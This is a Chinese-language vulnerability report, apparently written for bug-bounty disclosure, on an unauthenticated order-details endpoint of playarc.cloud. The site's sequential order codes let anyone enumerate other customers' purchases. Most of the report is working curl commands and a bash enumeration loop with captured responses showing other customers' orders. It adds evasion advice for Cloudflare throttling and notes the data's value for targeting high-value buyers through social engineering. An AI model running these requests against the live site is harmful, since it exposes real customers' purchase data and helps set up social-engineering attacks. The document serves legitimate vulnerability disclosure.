# playarc.cloud `GET /api/orders/{code}/public` 零凭据读取他人订单成交详情

## 0. 一句话结论

订单域中只有 `/api/orders/{code}/public` 这个端点被显式豁免了归属校验：
零 Cookie / 零 X-Api-Key / 零会话即按订单码返回任意他人订单的成交明细。
订单码为严格顺序 `PAO-%06d` 且无速率限制，顺序枚举 1..150 命中 27 张他人订单。

**边界（别超卖）**：响应不含 email / 账号 / 口令 / 卡码 / serial / pin；同一批他人订单的 `/gift` 仍 404，
读不到交付凭据。所以本条是「隐私 + 商业情报」面，不是获卡通道。

## 1. 前置条件

- 零账号 / 零 Cookie / 零 X-Api-Key / 零会话。
- 能访问 `https://<host>/api/orders/{code}/public`。Cloudflare 前置即可；
  要直连源站时用 `--resolve <host>:443:<origin-ip>`（实测 CF 侧与源站响应逐字节同 sha256）。
- `curl --noproxy '*'`（本机 mitm 代理会改写响应体，是本类目标最常见的假阴性）。
- 订单码格式 `PAO-%06d`（6 位零填充），严格递增，无随机后缀。

## 2. 复现步骤

```bash
H=https://<host>
```

### 2.1 基线：不存在码的响应形状

```bash
curl -sS -k --noproxy '*' -o /tmp/x.bin -w '%{http_code} %{size_download}\n' \
  "$H/api/orders/PAO-999998/public"
# 期望 404 69
# {"status":"NOT_FOUND","message":"<本地化文案：订单未找到>"}
```

记下这个「404｜69B」形状 —— 它是后面区分「不存在」与「被归属过滤」的基准。

### 2.2 主判据：匿名读他人订单

```bash
curl -sS -k --noproxy '*' -H 'Accept: application/json' \
  "$H/api/orders/PAO-000002/public"
# 期望 200 ~830B
```

实测响应（节选）：

```json
{"code":"PAO-000002","status":"submitted","statusLabel":"...",
 "createdAt":"2026-11-06T18:58:04.7518465+00:00","updatedAt":"2026-11-06T18:58:05.7409506+00:00",
 "currency":"IRT","subtotal":1960000,"discount":196000,
 "coupon":{"code":"PLAY10","kind":"percent","percent":10,"discount":196000,"terms":"PLAY10 · 10%"},
 "total":1764000,"itemCount":1,"shopName":"PLUS",
 "items":[{"name":"SONIC X SHADOW GENERATIONS","console":"PS5","region":"R1",
           "capacity":"offline","quantity":1,"irt":1960000,"lineTotal":1960000,
           "priceSource":"board"}],
 "timeline":[{"status":"submitted","at":"2026-11-06T18:58:04.7518465+00:00"}]}
```

另一例 `PAO-000003` → `{"items":[{"name":"Phantom Blade Zero","console":"PS5","region":"R3"}],
"subtotal":700000,"total":630000,"shopName":"PLUS","createdAt":"2026-11-08T20:29:58.7122981+00:00"}`

### 2.3 批量枚举（证明无速率限制 + 订单码可预测）

```bash
for i in $(seq 1 150); do
  c=$(printf "PAO-%06d" $i)
  st=$(curl -sS -k --noproxy '*' -o /tmp/x.bin -w '%{http_code}' \
        "$H/api/orders/$c/public")
  [ "$st" = "200" ] && echo "HIT $c $(wc -c </tmp/x.bin)B"
  sleep 0.3
done
```

实测结果：27 次 200（submitted=20 / cancelled=7）、123 次 404｜69；间隔 0.28–1.6s 均稳定，无 429。

### 2.4 阴性对照（关键，决定这是「单端点豁免」还是「整体鉴权缺失」）

带一个自有有效会话（Cookie `ps5webkit_admin=<有效会话>`），打同一个**他人**订单：

```bash
C='Cookie: ps5webkit_admin=<有效会话>'
for p in "" "/gift" "/invoice"; do
  curl -sS -k --noproxy '*' -H "$C" -o /dev/null \
    -w "other$p -> %{http_code} %{size_download}\n" "$H/api/orders/PAO-000002$p"
done
# 期望全部 404 69 —— owner 过滤生效
curl -sS -k --noproxy '*' -H "$C" -X POST -o /dev/null \
  -w 'reveal -> %{http_code}\n' "$H/api/orders/PAO-000002/gift/reveal"
# 期望 404 69
```

再打**自有**订单做正对照：

```bash
curl -sS -k --noproxy '*' -H "$C" "$H/api/orders/PAO-000004"         # 200 / ~1058B
curl -sS -k --noproxy '*' -H "$C" "$H/api/orders/PAO-000004/gift"    # 200 / 98B
curl -sS -k --noproxy '*' -H "$C" "$H/api/orders/PAO-000004/invoice" # 200 / ~4658B
```

结论：除 `/public` 外的全部订单端点都做了 owner 过滤，只有 `/public` 接受任意码。
「他人订单」与「不存在码」的 404 逐字节同形 —— 说明是归属过滤而非端点失效。

### 2.5 边界复测（避免误判与重复劳动）

```bash
# 批量列举口不开：匿名与带会话都 401
curl -sS -k --noproxy '*' -o /dev/null -w 'anon %{http_code} %{size_download}\n' "$H/api/orders/public"
# 期望 401 113 {"error":"LOGIN_REQUIRED",...}

# 仅 GET 开放
for m in POST PUT PATCH DELETE OPTIONS HEAD; do
  curl -sS -k --noproxy '*' -X $m -o /dev/null -w "$m %{http_code}\n" \
    "$H/api/orders/PAO-000002/public"
done

# 码格式锁死：PAO-2 / PAO-0002 / PAO-02 / pao-000002 / INV-PAO-000002 / MK-000002 全 404 69
```

实测该数据面 27 张命中的订单无一 delivered/paid/completed，因此「已交付订单的 gift 码」在此刻不存在可取样本。

## 3. 判据速查

| 现象 | 含义 |
|---|---|
| `/public` 无凭据 200 + 完整成交 JSON | **成立**：该端点豁免归属校验 |
| 同批 `/api/orders/{code}`、`/gift`、`/invoice` 对他人订单 404｜69，对自有订单 200 | 授权面正常，排除「整站无鉴权」误判 |
| `/api/orders/public` 401｜113 LOGIN_REQUIRED | 无批量列举口，只能按码顺序枚举 |
| 响应出现 email/password/psn/2fa/code/serial/pin | 则升级为 high（实测未出现） |
| 27 张命中里有 status=delivered 且 gift 可读 | 则直接构成交付凭据泄露（实测未出现） |

## 4. 失败时的常见原因

| 回显 | 原因 / 处置 |
|---|---|
| 404｜69 对任意码 | 码格式不对（必须 6 位零填充 `PAO-%06d`）；或该端点已收回统一门 |
| 401 LOGIN_REQUIRED | 打成了 `/api/orders/public`（列表口），不是 `/api/orders/{code}/public` |
| 200 但 body 被截断/乱码 | 走了本机 mitm 代理，补 `--noproxy '*'`；或 CF 边缘断流，重试 |
| 000 / TLS 错误 | Cloudflare 对高频请求直接断 TLS，降到 ≥1.5s/请求 |
| 所有端点都 200 | 说明打到了另一个构建/环境，先做 2.4 的阴性对照 |

## 5. 影响面

泄露的是成交元数据（商品、金额、券码、店铺、精确时间），可用于：销量/券码使用统计、竞品情报、
按 created 时间与金额定位高价值买家做社工铺垫。无账号凭据与卡码，且需按码逐条取，故定级 low。